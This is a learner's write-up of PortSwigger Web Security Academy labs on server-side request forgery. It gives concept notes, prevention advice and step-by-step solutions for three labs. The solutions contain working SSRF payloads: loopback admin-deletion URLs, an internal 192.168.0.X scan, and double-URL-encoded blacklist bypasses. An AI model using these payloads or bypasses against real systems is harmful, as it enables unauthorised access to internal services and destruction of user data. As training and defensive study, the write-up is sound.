# Server-Side Request Forgery (SSRF) Attacks — PortSwigger Web Security Academy

![Server-Side Request Forgery](images/overview/ssrf.png)

﷽

## Concept

Server-side request forgery (SSRF) is a vulnerability that occurs when an application fetches a URL supplied by the user. Because the request is made by the server itself, an attacker can reach internal services that trust requests from the server's own network, including its localhost, which a browser normally cannot reach.

- **Basic SSRF:** the fetched host and path are fully attacker-controlled (e.g. `http://localhost/admin`), reaching loopback-only functions.
- **SSRF against internal networks:** the server can be made to scan private ranges (e.g. `192.168.0.0/24`) and reach other back-end systems from its trusted position.
- **Blacklist filters:** blocked strings such as `localhost` or `/admin` can be bypassed when the filter and the fetcher interpret the URL differently — for example, double URL-encoding that the back-end decodes twice.
- **Bypass via open redirection:** an allowed host that redirects to an internal address passes the initial check — remaining lab (todo).
- **Blind SSRF:** the response is not returned to the attacker; only an out-of-band interaction (e.g. Burp Collaborator) reveals the request — remaining lab (todo).
- **Prevention:** allowlist permitted hosts and schemes, never rely on a blacklist; block loopback, private, and link-local addresses at request time, re-validate redirects, and protect cloud metadata endpoints (e.g. IMDSv2).

---

<details>
<summary>Basic SSRF against the local server</summary>

**What I did:**

1. Opened a product page and clicked **Check stock** — page showed `482 units` (London).
2. Intercepted `POST /product/stock`. Default body starts with `stockApi=http://stock.weliketoshop.net:8080/…`.
3. Tested `stockApi=http://localhost/` → homepage rendered.
4. Used Burp's “Show response in browser” action.
5. Baseline — requested `/admin` directly from browser → `401 Unauthorized`.
6. Pointed stock check at `http://localhost/admin` → admin panel returned.
7. Found deletion endpoint: `GET /admin/delete?username=carlos` → `401` direct.
8. Sent delete through SSRF: `stockApi=http://localhost/admin/delete?username=carlos` → `302 Found`, `Location: /admin`.
9. Lab banner confirms “Solved”.

**Why it worked:** the admin interface accepts requests “from loopback” (page text visible), and the stock check makes the server fetch attacker-controlled URLs — so `http://localhost/admin…` arrives as a trusted loopback request.

**Screenshots:**

![Product page “Six Pack Beer Belt”, Check stock, “482 units”](images/basic-ssrf-against-local-server/02-stock-check-result.png)

![Burp history, POST /product/stock selected, stockApi in body](images/basic-ssrf-against-local-server/03-intercept-stock-request.png)

![Repeater view of original request, response 200 OK](images/basic-ssrf-against-local-server/04-original-stock-api-request.png)

![stockApi=http://localhost/ → rendered homepage response](images/basic-ssrf-against-local-server/05-test-localhost.png)

![Same localhost/ request, Burp context menu “Open response in browser”](images/basic-ssrf-against-local-server/06-localhost-request-in-burp.png)

![Burp dialog “Show response in browser”](images/basic-ssrf-against-local-server/07-show-response-in-browser.png)

![Browser page “Admin interface only available … from loopback”](images/basic-ssrf-against-local-server/08-admin-access-restriction.png)

![Burp history — GET /admin → 401](images/basic-ssrf-against-local-server/09-direct-admin-request-401.png)

![GET /admin response “401 Unauthorized”](images/basic-ssrf-against-local-server/10-admin-unauthorized-response.png)

![stockApi=http://localhost/admin → admin panel, Users wiener & carlos](images/basic-ssrf-against-local-server/11-ssrf-access-admin-panel.png)

![Same localhost/admin request, Burp context menu visible](images/basic-ssrf-against-local-server/12-admin-user-list.png)

![Burp dialog “Show response in browser”](images/basic-ssrf-against-local-server/13-admin-response-in-browser.png)

![Rendered admin panel in browser — wiener / carlos, Delete](images/basic-ssrf-against-local-server/14-admin-panel-users.png)

![Direct page “Admin interface only available … from loopback”](images/basic-ssrf-against-local-server/15-direct-admin-restriction.png)

![Request line “GET /admin/delete?username=carlos” → 401](images/basic-ssrf-against-local-server/16-carlos-delete-endpoint.png)

![Direct delete request, response “401 Unauthorized”](images/basic-ssrf-against-local-server/17-direct-delete-request-401.png)

![stockApi=http://localhost/admin/delete?username=carlos → 302, Location: /admin](images/basic-ssrf-against-local-server/18-ssrf-delete-request.png)

![Banner “Solved”, “User deleted successfully!”, Users: wiener only](images/basic-ssrf-against-local-server/19-solved.png)

</details>

<details>
<summary>Basic SSRF against another back-end system</summary>

**What I did:**

1. Opened a product and clicked **Check stock**.
2. Intercepted `POST /product/stock`. Default body points at `192.168.0.1:8080`.
3. Tested `stockApi=http://127.0.0.1` → `500` (no admin on this localhost).
4. Tested `stockApi=http://192.168.0.1:8080/admin` → `400 Missing parameter`.
5. Scanned range with Burp Intruder: Sniper, Numbers payload in last octet of `192.168.0.X:8080/admin`, 255 payloads.
6. Payload **48** stands out: `200`/3376 vs neighbours `500`/2581 → admin panel on `192.168.0.48:8080`.
7. Request line shows delete path `/admin/delete?username=carlos` on `.48:8080`.
8. Sent delete through SSRF: `stockApi=http://192.168.0.48:8080/admin/delete?username=carlos` → `302`.
9. Lab banner confirms completion.

**Why it worked:** the stock check fetches an attacker-controlled URL server-side, so I could port-scan the internal `192.168.0.0/24` from the server's position and reach the unauthenticated admin service on `.48:8080` — a host my browser cannot route to directly.

**Screenshots:**

![Product page “High-End Gift Wrapping” with “Check stock” button](images/basic-ssrf-against-another-back-end-system/01-product-check-stock.png)

![Burp history, POST /product/stock selected, stockApi=…192.168.0.1:8080…](images/basic-ssrf-against-another-back-end-system/02-intercept-post-product-stock.png)

![Repeater view of same request, response 200 OK](images/basic-ssrf-against-another-back-end-system/03-repeater-original-request-200.png)

![stockApi=http://127.0.0.1 → 500 “Could not connect to external stock check service”](images/basic-ssrf-against-another-back-end-system/04-localhost-test-500.png)

![stockApi=http://192.168.0.1:8080/admin → 400 “Missing parameter”](images/basic-ssrf-against-another-back-end-system/05-test-192-168-0-1-admin-400.png)

![Intruder Sniper + Numbers payload, request count 255, template …192.168.0.X:8080/admin](images/basic-ssrf-against-another-back-end-system/06-intruder-scan-192-168-0-x-8080.png)

![Intruder results — payload 48 → 200/3376 vs others 500/2581; admin panel (wiener, carlos)](images/basic-ssrf-against-another-back-end-system/07-intruder-result-payload-48-admin-panel.png)

![Burp dialog “Show response in browser” with burpsuite/show/1/… URL](images/basic-ssrf-against-another-back-end-system/08-burp-show-response-in-browser.png)

![Request line “GET /http://192.168.0.48:8080/admin/delete?username=carlos HTTP/2”](images/basic-ssrf-against-another-back-end-system/09-browser-delete-request-line.png)

![stockApi=http://192.168.0.48:8080/admin/delete?username=carlos → 302, Location: …/admin](images/basic-ssrf-against-another-back-end-system/10-ssrf-delete-carlos-302.png)

![“Congratulations, you solved the lab!”](images/basic-ssrf-against-another-back-end-system/11-solved.png)

</details>

<details>
<summary>Blind SSRF with out-of-band detection</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>

<details>
<summary>SSRF with blacklist-based input filter</summary>

**What I did:**

1. Opened a product page and clicked **Check stock** — page showed `602 units` (London).
2. Intercepted `POST /product/stock`. Original body: `stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`.
3. Tested `stockApi=http://localhost/` → `400` “External stock check blocked for security reasons” (blacklist active).
4. Bypassed `localhost` with double URL encoding: `http://Local%2568ost/` (`%2568` → `%68` → `h`) — homepage fetched.
5. Tested `http://local%2568ost/admin/` → still `400` blocked.
6. Double-encoded `a` in `admin`: `http://Local%2568ost/%2561dmin/` (`%2561` → `%61` → `a`) → admin panel returned.
7. Applied same encoding to delete endpoint: `stockApi=http://Local%2568ost/%2561dmin/delete?username=carlos` → `302` redirect back to `/admin`.
8. Lab banner: “Congratulations, you solved the lab!”

**Why it worked:** the blacklist matched the literal strings `localhost` and `/admin` after at most one decode, while the back-end decoded twice — double-encoding one letter in each blocked string (`%2568` for `h`, `%2561` for `a`) kept the literal blocked words out of the raw request but still resolved to `http://localhost/admin` server-side.

**Screenshots:**

![Product page “Sprout More Brain Power”, Check stock, “602 units”](images/ssrf-with-blacklist-based-input-filter/01-product-check-stock.png)

![Burp history, POST /product/stock selected, stockApi in body](images/ssrf-with-blacklist-based-input-filter/02-intercept-post-product-stock.png)

![Repeater view of original request, response 200 OK](images/ssrf-with-blacklist-based-input-filter/03-repeater-original-request-200.png)

![stockApi=http://localhost/ → 400 “External stock check blocked for security reasons”](images/ssrf-with-blacklist-based-input-filter/04-localhost-blocked-400.png)

![stockApi=http://Local%2568ost/ → inspector decodes to localhost, homepage rendered](images/ssrf-with-blacklist-based-input-filter/05-double-encode-h-localhost-root.png)

![stockApi=http://local%2568ost/admin/ → 400 blocked](images/ssrf-with-blacklist-based-input-filter/06-double-encode-h-admin-blocked-400.png)

![stockApi=http://Local%2568ost/%2561dmin/ → inspector decodes to http://localhost/admin/, admin panel rendered](images/ssrf-with-blacklist-based-input-filter/07-double-encode-localhost-admin-panel.png)

![Burp dialog “Show response in browser”, burpsuite/show/5/… URL](images/ssrf-with-blacklist-based-input-filter/08-burp-show-response-in-browser.png)

![Browser page “Admin interface only available … from loopback”](images/ssrf-with-blacklist-based-input-filter/09-direct-admin-restriction.png)

![stockApi=http://Local%2568ost/%2561dmin/delete?username=carlos → 302, Location: /admin](images/ssrf-with-blacklist-based-input-filter/10-ssrf-delete-carlos-302.png)

![“Congratulations, you solved the lab!”](images/ssrf-with-blacklist-based-input-filter/11-solved.png)

</details>

<details>
<summary>SSRF with filter bypass via open redirection vulnerability</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>

<details>
<summary>Blind SSRF with Shellshock exploitation</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>

<details>
<summary>SSRF with whitelist-based input filter</summary>

Status: Todo — not solved yet.

**Screenshots:** none yet.

</details>
